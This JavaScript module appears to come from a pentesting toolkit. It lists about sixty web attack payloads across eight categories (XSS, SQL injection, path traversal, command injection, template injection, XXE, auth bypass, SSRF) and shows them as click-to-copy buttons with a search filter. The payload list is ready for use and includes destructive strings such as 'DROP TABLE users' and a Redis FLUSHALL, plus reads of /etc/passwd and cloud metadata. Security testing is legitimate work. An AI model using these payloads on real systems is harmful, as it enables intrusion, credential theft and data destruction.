// Payload Chest Module — Phase 9: Polyglots + Search Bar
// A comprehensive reference with 60+ payloads across 8 categories.

export const PAYLOADS = {
    '🧬 XSS Polyglots': [
        // These trigger XSS across multiple different HTML contexts
        `jaVasCript:/*-/*\`/*\\`/*'/*"/**/(/* */oNcliCk = alert())//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>`
        , `''>><svg/onload=eval(atob('YWxlcnQoMSk='))>`
        , `<img src=1 href=1 onerror="javascript:alert(1)"></img>`
        , `<audio><source onerror="javascript:alert(1)">`
        , `<!--><svg/onload=alert(1)-->`
    ],
    '💉 SQL Injection': [
        `' OR 1=1--`,
        `' OR '1'='1`,
        `' UNION SELECT NULL,NULL,NULL--`,
        `' UNION SELECT table_name,NULL,NULL FROM information_schema.tables--`,
        `admin'--`,
        `' OR 1=1 #`,
        `') OR ('1'='1`,
        `1; DROP TABLE users--`,
        `' AND (SELECT SLEEP(5))--`,
        `' AND 1=CONVERT(int, (SELECT TOP 1 table_name FROM information_schema.tables))--`
    ],
    '📁 LFI / Path Traversal': [
        `../../../etc/passwd`,
        `..\\..\\..\\windows\\win.ini`,
        `....//....//....//etc/passwd`,
        `php://filter/convert.base64-encode/resource=index.php`,
        `php://filter/read=string.rot13/resource=index.php`,
        `php://input`,
        `/proc/self/environ`,
        `/proc/self/cmdline`,
        `/var/log/apache2/access.log`,
        `phar://`,
        `zip://`
    ],
    '💻 RCE / Command Injection': [
        `; ls -la`,
        `| id`,
        "`id`",
        `$(id)`,
        `& whoami`,
        `|| cat /etc/passwd`,
        `; ping -c 1 127.0.0.1`,
        `%0a id`,
        `127.0.0.1 | cat /etc/passwd`
    ],
    '🎨 SSTI (Template Injection)': [
        `{{7*7}}`,
        `{{7*'7'}}`,
        `${7 * 7}`,
        `<%= 7*7 %>`,
        `#{7*7}`,
        `{{config}}`,
        `{{''.__class__.__mro__[2].__subclasses__()}}`,
        `{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}`
    ],
    '🔑 XXE (XML Injection)': [
        `<?xml version="1.0"?><!DOCTYPE data [<!ENTITY file SYSTEM "file:///etc/passwd">]><data>&file;</data>`,
        `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/"> ]><foo>&xxe;</foo>`
    ],
    '🔓 Auth Bypass': [
        `admin' or 1=1--`,
        `' OR 1=1--`,
        `anything' OR 'x'='x`,
        `admin' /*`,
        `' OR 'x'='x`,
        `admin\`--`,
    ],
    '🌐 SSRF': [
        `http://127.0.0.1/`,
        `http://localhost/`,
        `http://169.254.169.254/latest/meta-data/`,
        `http://[::1]/`,
        `http://0.0.0.0/`,
        `dict://127.0.0.1:6379/`,
        `gopher://127.0.0.1:6379/_FLUSHALL%0d%0a`
    ]
};

export class PayloadChest {
    constructor(container) {
        this.container = container;
        this.render();
    }

    render() {
        this.container.innerHTML = '';

        // Search Bar
        const searchBar = document.createElement('input');
        searchBar.type = 'text';
        searchBar.placeholder = '🔍 Filter payloads...';
        searchBar.style.cssText = `
            width: 100%; padding: 6px 10px; margin-bottom: 16px; border-radius: 4px;
            background: var(--bg-color); border: 1px solid var(--border);
            color: var(--text-primary); font-size: 12px; box-sizing: border-box;
        `;
        searchBar.addEventListener('input', () => this.filter(searchBar.value));
        this.container.appendChild(searchBar);

        // Payload sections
        this.sectionsEl = document.createElement('div');
        this.sectionsEl.id = 'payload-sections';
        this.container.appendChild(this.sectionsEl);

        for (const [category, payloads] of Object.entries(PAYLOADS)) {
            const section = document.createElement('div');
            section.className = 'payload-section';
            section.dataset.category = category.toLowerCase();

            const title = document.createElement('h4');
            title.textContent = category;
            section.appendChild(title);

            const list = document.createElement('div');
            list.className = 'payload-list';

            payloads.forEach(p => {
                const btn = document.createElement('button');
                btn.className = 'payload-btn';
                btn.textContent = p;
                btn.title = 'Click to Copy';
                btn.dataset.payload = p.toLowerCase();
                btn.onclick = () => {
                    navigator.clipboard.writeText(p);
                    const orig = btn.textContent;
                    btn.textContent = '✓ Copied!';
                    btn.style.borderColor = 'var(--accent)';
                    btn.style.color = 'var(--accent)';
                    setTimeout(() => {
                        btn.textContent = orig;
                        btn.style.borderColor = '';
                        btn.style.color = '';
                    }, 1000);
                };
                list.appendChild(btn);
            });

            section.appendChild(list);
            this.sectionsEl.appendChild(section);
        }
    }

    filter(query) {
        const q = query.toLowerCase();
        this.sectionsEl.querySelectorAll('.payload-section').forEach(section => {
            let anyVisible = false;
            section.querySelectorAll('.payload-btn').forEach(btn => {
                const match = btn.dataset.payload.includes(q) || section.dataset.category.includes(q);
                btn.style.display = match ? '' : 'none';
                if (match) anyVisible = true;
            });
            section.style.display = anyVisible ? '' : 'none';
        });
    }
}
